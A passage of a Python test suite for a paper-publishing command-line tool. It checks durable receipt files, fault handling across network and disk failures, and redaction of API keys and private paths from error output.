                            failed == "both" or (failed == "result" and dst == self.result.name)
                            or (failed == "pending" and dst == self.pending.name))):
                        raise OSError(self.key)
                    return operation(src, dst, **kwargs)

                def upload(*args, **kwargs):
                    self.assertEqual(json.loads(self.pending.read_text())["outcome"], "pending")
                    return "1234abcd"

                with mock.patch.object(os, "replace", side_effect=lambda *a, **kw: fail_write(replace, *a, **kw)), \
                        mock.patch.object(os, "link", side_effect=lambda *a, **kw: fail_write(link, *a, **kw)), \
                        mock.patch.object(ap, "upload", side_effect=upload) as send, \
                        mock.patch.object(ap, "tool", return_value=self.success) as publish:
                    with self.assertRaises(ap.Refusal) as caught:
                        self.attempt()
                self.assertNotIn(self.key, str(caught.exception))
                if failed == "initial":
                    send.assert_not_called()
                    publish.assert_not_called()
                    self.assertFalse(self.pending.exists())
                    continue
                if failed == "result":
                    publish.assert_called_once()
                    self.assertTrue(json.loads(self.pending.read_text())["published"])
                else:
                    publish.assert_not_called()
                    self.assertEqual(json.loads(self.pending.read_text())["outcome"], "pending")
                self.assertIn("receipt storage failure", str(caught.exception))
                if failed == "pending":
                    self.assertEqual(json.loads(self.result.read_text())["outcome"], "unknown")
                    self.result.unlink()
                self.retry_blocked()

    def test_cli_validation_and_legacy_marker(self):
        self.snapshot()
        args = ["--root", str(self.root), *self.args]
        with self.assertRaisesRegex(ap.Refusal, "validation") as caught:
            ap._cli([*args, "--control-ref", str(self.tmp)])
        self.assertNotIn(str(self.tmp), str(caught.exception) + self.err.getvalue())
        self.assertIsNone(caught.exception.__context__)
        self.assertFalse(self.pending.exists())
        legacy = b'{"outcome":"unknown","published":false}'
        self.pending.write_bytes(legacy)
        with self.assertRaisesRegex(ap.Refusal, "unreconciled") as caught:
            ap._cli(args)
        self.assertNotIn(str(self.tmp), str(caught.exception))
        self.assertEqual(self.pending.read_bytes(), legacy)

    def test_diagnostic_transport_boundaries(self):
        sentinel = "PRIVATE-NEVER-EMIT"
        # Each row stops at a different boundary of the real decoders.
        for i, (stop, fault, confirmed, operation, failure, status) in enumerate((
            (0, TimeoutError(sentinel), "validation", "instructions_request", "timeout", None),
            (0, b"bad", "instructions_reply", "instructions_decode", "invalid_response", 200),
            (1, KeyboardInterrupt(sentinel), "instructions_decoded", "pdf_transfer", "interrupted", None),
            (1, b'{"pdfId":"bad"}', "pdf_reply", "pdf_id_decode", "invalid_response", 200),
            (2, urllib.error.HTTPError(sentinel, 503, sentinel, {}, io.BytesIO()),
             "pdf_id_valid", "publication_request", "http", 503),
            (2, urllib.error.HTTPError(sentinel, True, sentinel, {}, io.BytesIO()),
             "pdf_id_valid", "publication_request", "http", None),
            (2, b"bad", "publication_reply", "reply_parse", "invalid_response", 200),
        )):
            with self.subTest(operation=operation, status=status):
                self.snapshot(str(i))
                calls = []

                def transport(request, timeout):
                    n = len(calls)
                    calls.append(json.loads(self.pending.read_text())["diagnostic"])
                    if n == stop:
                        if isinstance(fault, BaseException):
                            raise fault
                        data = fault
                    elif n == 0:
                        command = "curl https://storage.googleapis.com/" + sentinel + " -F file=@paper.pdf"
                        data = json.dumps({"jsonrpc": "2.0", "id": json.loads(request.data)["id"],
                                           "result": {"content": [{"text": command}]}}).encode()
                    else:
                        data = b'{"pdfId":"abcd1234abcd1234"}'
                    response = io.BytesIO(data)
                    response.status = 200
                    return response

                with mock.patch.object(ap.OPENER, "open", side_effect=transport):
                    with self.assertRaises(ap.Refusal) as caught:
                        self.attempt()
                self.assertEqual([d["operation"] for d in calls],
                                 ["instructions_request", "pdf_transfer", "publication_request"][:stop+1])
                for n, d in enumerate(calls):
                    self.assertIs(d["publication_possible"], n == 2)
                    self.assertIs(d["pdf_id_valid"], n == 2)
                    self.assertIsNone(d["http_status"])
                saved = json.loads(self.pending.read_text())
                self.assertEqual(saved, json.loads(self.result.read_text()))
                self.assertEqual(saved["diagnostic"], {
                    "operation": operation, "confirmed": confirmed, "failure": failure,
                    "http_status": status, "pdf_id_valid": stop == 2,
                    "remote_action_possible": True, "publication_possible": stop == 2,
                    "storage_failure": False,
                })
                self.assertIsNone(caught.exception.__context__)
                for secret in (sentinel, self.key, str(self.tmp), "abcd1234abcd1234", "curl"):
                    self.assertNotIn(secret, self.pending.read_text() + self.out.getvalue()
                                     + self.err.getvalue() + str(caught.exception))
                self.retry_blocked()
                self.result.unlink()

    def test_exit_inside_publication_leaves_intent(self):
        self.snapshot()
        child = os.fork()
        if child == 0:
            try:
                with mock.patch.object(ap, "upload", return_value="01234567"), \
                        mock.patch.object(ap, "tool", side_effect=lambda *_: os._exit(42)):
                    self.attempt()
            finally:
                os._exit(1)
        self.assertEqual(os.waitstatus_to_exitcode(os.waitpid(child, 0)[1]), 42)
        d = json.loads(self.pending.read_text())["diagnostic"]
        self.assertEqual(d["operation"], "publication_request")
        self.assertTrue(d["publication_possible"])
        self.assertFalse(self.result.exists())
        self.retry_blocked()

    def test_broken_display_keeps_classification(self):
        for i, (reply, outcome) in enumerate(((self.success, "published"),
                                               ('{"status":"in_review"}', "in_review"),
                                               ('{"status":"queued"}', "ambiguous"))):
            self.snapshot(str(i))
            with mock.patch.object(ap, "upload", return_value="12345678"), \
                    mock.patch.object(ap, "tool", return_value=reply), \
                    mock.patch.object(self.out, "flush", side_effect=BrokenPipeError(self.key)):
                with self.assertRaisesRegex(ap.Refusal, "display failure") as caught:
                    self.attempt()
            pending = json.loads(self.pending.read_text())
            self.assertEqual(pending["outcome"], outcome)
            self.assertEqual(json.loads(self.result.read_text())["outcome"], outcome)
            self.assertEqual(pending["diagnostic"]["failure"], "display")
            self.assertEqual(pending["diagnostic"]["confirmed"], "result_write")
            self.assertNotIn(self.key, str(caught.exception) + self.out.getvalue())
            self.retry_blocked()
            self.result.unlink()

    def test_platform_error_after_broken_note_is_not_storage(self):
        self.snapshot()
        fdopen, fired, calls = os.fdopen, [], []

        def open_file(fd, mode, *args, **kwargs):
            stream = fdopen(fd, mode, *args, **kwargs)
            attempt = ap._active.get()
            if mode == "wb" and attempt and attempt.operation == "reply_parse" and not fired:
                fired.append(1)
                stream.write = mock.Mock(side_effect=OSError(28, self.key))
            return stream

        def transport(request, timeout):
            calls.append(request)
            if len(calls) == 2:
                return io.BytesIO(b'{"pdfId":"abcd1234abcd1234"}')
            command = "curl https://storage.googleapis.com/slot -F file=@paper.pdf"
            body = ({"result": {"content": [{"text": command}]}} if len(calls) == 1
                    else {"error": {"code": -1, "message": self.key}})
            body.update(jsonrpc="2.0", id=json.loads(request.data)["id"])
            return io.BytesIO(json.dumps(body).encode())

        with mock.patch.object(os, "fdopen", open_file), mock.patch.object(ap.OPENER, "open", side_effect=transport):
            with self.assertRaisesRegex(ap.Refusal, "failure=invalid_response"):
                self.attempt()
        diagnostic = json.loads(self.pending.read_text())["diagnostic"]
        self.assertEqual(diagnostic["failure"], "invalid_response")
        self.assertTrue(diagnostic["storage_failure"])
        self.retry_blocked()

    def test_broken_write_after_reply(self):
        for operation in ("reply_parse", "classification", "receipt_build"):
            with self.subTest(operation=operation):
                self.result = self.tmp / (operation + ".json")
                self.snapshot(operation)
                fdopen = os.fdopen
                fired = []

                def open_file(fd, mode, *args, **kwargs):
                    stream = fdopen(fd, mode, *args, **kwargs)
                    attempt = ap._active.get()
                    if mode == "wb" and attempt and attempt.operation == operation and not fired:
                        fired.append(operation)
                        stream.write = mock.Mock(side_effect=OSError(28, self.key))
                    return stream

                with mock.patch.object(os, "fdopen", open_file), mock.patch.object(
                        ap, "upload", return_value="12345678"), mock.patch.object(
                        ap, "tool", return_value=self.success) as publish:
                    with self.assertRaisesRegex(ap.Refusal, "storage failure") as caught:
                        self.attempt()
                publish.assert_called_once()
                self.assertEqual(fired, [operation])
                self.assertIn("storage_operation=" + operation, str(caught.exception))
                self.assertNotIn(self.key, str(caught.exception))
                for path in (self.pending, self.result):
                    record = json.loads(path.read_text())
                    self.assertTrue(record["published"])
                    self.assertEqual(record["url"], json.loads(self.success)["url"])
                    self.assertTrue(record["diagnostic"]["storage_failure"])
                self.retry_blocked()
                self.result.unlink()

    def test_one_fault_at_every_sync(self):
        # File then directory sync for each primary checkpoint and the copy.
        stages = ("state_dir", "instructions_request", "instructions_decode", "pdf_transfer",
                  "pdf_id_decode", "publication_request", "reply_parse",
                  "classification", "receipt_build", "durable_write", "result_write",
                  "copy", "display", "complete")
        # Count the actual syncs, including any performed by the lock helper.
        for fault in (OSError, KeyboardInterrupt):
            for k in range(1, 2 * len(stages) + 1):
                stage = stages[(k - 1) // 2]
                with self.subTest(fault=fault, k=k, stage=stage):
                    self.result = self.tmp / f"{fault.__name__}-{k}.json"
                    self.snapshot(f"{fault.__name__}-{k}")
                    calls = []
                    sync = os.fsync
                    count = 0

                    def fail_once(fd):
                        nonlocal count
                        count += 1
                        if count == k:
                            raise fault(self.key)
                        sync(fd)

                    def transport(request, timeout):
                        calls.append(json.loads(self.pending.read_text())["diagnostic"]["operation"])
                        if len(calls) == 2:
                            return io.BytesIO(b'{"pdfId":"abcd1234abcd1234"}')
                        command = "curl https://storage.googleapis.com/slot -F file=@paper.pdf"
                        value = command if len(calls) == 1 else self.success
                        return io.BytesIO(json.dumps({
                            "jsonrpc": "2.0", "id": json.loads(request.data)["id"],
                            "result": {"content": [{"type": "text", "text": value}]},
                        }).encode())

                    with mock.patch.object(os, "fsync", fail_once), mock.patch.object(
                            ap.OPENER, "open", side_effect=transport):
                        with self.assertRaises(ap.Refusal) as caught:
                            ap._cli(["--root", str(self.root), *self.args])
                    message = str(caught.exception)
                    self.assertNotIn(self.key, message)
                    self.assertGreaterEqual(count, k)
                    expected = [name for name in stages[:(k - 1) // 2]
                                if name in ("instructions_request", "pdf_transfer", "publication_request")]
                    self.assertEqual(calls, expected)
                    if k > 4:
                        record = json.loads(self.pending.read_text())
                        diagnostic = record["diagnostic"]
                        self.assertEqual(diagnostic["storage_failure"], fault is OSError)
                        reason = "storage" if fault is OSError else "interrupted"
                        self.assertEqual(diagnostic["failure"], reason)
                        self.assertIn("failure=" + reason, message)
                        accepted = k > (12 if fault is OSError else 18)
                        self.assertEqual(record["published"], accepted)
                        if accepted:
                            self.assertEqual(record["url"], json.loads(self.success)["url"])
                            self.assertIn("platform outcome: published", message)
                        if stage == "result_write":
                            self.assertTrue(json.loads(self.result.read_text())["published"])
                        if stage == "copy" and k % 2:
                            self.assertFalse(self.result.exists())
                    if self.pending.exists():
                        self.retry_blocked()
                    self.result.unlink(missing_ok=True)

    def test_fixed_cli_guard_messages(self):
        self.snapshot()
        args = ["--root", str(self.root), *self.args]

        def refused(reason, argv=args):
            with self.assertRaisesRegex(ap._PublicRefusal, reason) as caught:
                ap._cli(argv)
            for private in (self.key, str(self.tmp), self.paper, "refs/heads/control"):
                self.assertNotIn(private, str(caught.exception))
            self.assertFalse(self.pending.exists())

        with mock.patch.dict(os.environ, {"ALPHAXIV_API_KEY": ""}):
            refused("not set")
        with mock.patch.dict(os.environ, {"ALPHAXIV_API_KEY": "bad"}):
            refused("unsupported")
        refused("not the approved release", args + ["--release", self.key])
        with ap.publish_lock(self.root / ".git"):
            refused("already in progress")
        self.result.touch()
        refused("result destination")
        self.result.unlink()
        (self.root / "papers/manifest.toml").write_text('release = "preprint-v1.0.0"')
        refused("uncommitted changes")
        _git_run(self.root, "checkout", "--", "papers/manifest.toml")
        _git_run(self.root, "checkout", "control")
        refused("not the commit tagged")
        self.snapshot("unconfirmed", control_owner_confirmed=False)
        refused("not confirmed", ["--root", str(self.root), *self.args])

    def test_full_disk_at_each_checkpoint(self):
        for i, operation in enumerate(("instructions_request", "publication_request", "reply_parse",
                                       "classification", "receipt_build", "durable_write",
                                       "result_write", "display", "complete")):
            with self.subTest(operation=operation):
                self.snapshot(str(i))
                original = os.fsync
                serialize = ap._Attempt.text
                full = False

                def text(attempt):
                    nonlocal full
                    full |= attempt.operation == operation
                    return serialize(attempt)

                def sync(fd):
                    if full:
                        raise OSError(28, self.key)
                    original(fd)

                with mock.patch.object(ap._Attempt, "text", text), mock.patch.object(os, "fsync", sync), \
                        mock.patch.object(ap, "upload", return_value="12345678") as upload, \
                        mock.patch.object(ap, "tool", return_value=self.success) as publish:
                    with self.assertRaises(ap.Refusal) as caught:
                        self.attempt()
                self.assertNotIn(self.key, str(caught.exception))
                if i == 0:
                    upload.assert_not_called()
                    self.assertFalse(self.pending.exists())
                else:
                    self.assertIn("storage failure", str(caught.exception))
                    prior = json.loads(self.pending.read_text())
                    if i >= 2:
                        self.assertIn("platform outcome: published", str(caught.exception))
                        self.assertIn("may not have been saved", str(caught.exception))
                    self.assertEqual(prior["published"], i >= 6)
                    self.assertEqual(prior["diagnostic"]["publication_possible"], i >= 2)
                    self.retry_blocked()
                self.assertEqual(publish.call_count, int(i >= 2))
                self.result.unlink(missing_ok=True)

    def test_directory_sync_failure_after_classified_replace(self):
        self.snapshot()
        original = os.fsync

        def sync(fd):
            if stat.S_ISDIR(os.fstat(fd).st_mode) and self.pending.exists():
                if json.loads(self.pending.read_text())["published"]:
                    raise OSError(28, self.key)
            original(fd)

        with mock.patch.object(ap, "upload", return_value="12345678"), \
                mock.patch.object(ap, "tool", return_value=self.success), \
                mock.patch.object(os, "fsync", sync):
            with self.assertRaisesRegex(ap.Refusal, "storage failure"):
                self.attempt()
        for path in (self.pending, self.result):
            record = json.loads(path.read_text())
            self.assertTrue(record["published"])
            self.assertTrue(record["diagnostic"]["storage_failure"])
            self.assertEqual(record["diagnostic"]["operation"], "durable_write")
        self.retry_blocked()


if __name__ == "__main__":
    unittest.main()
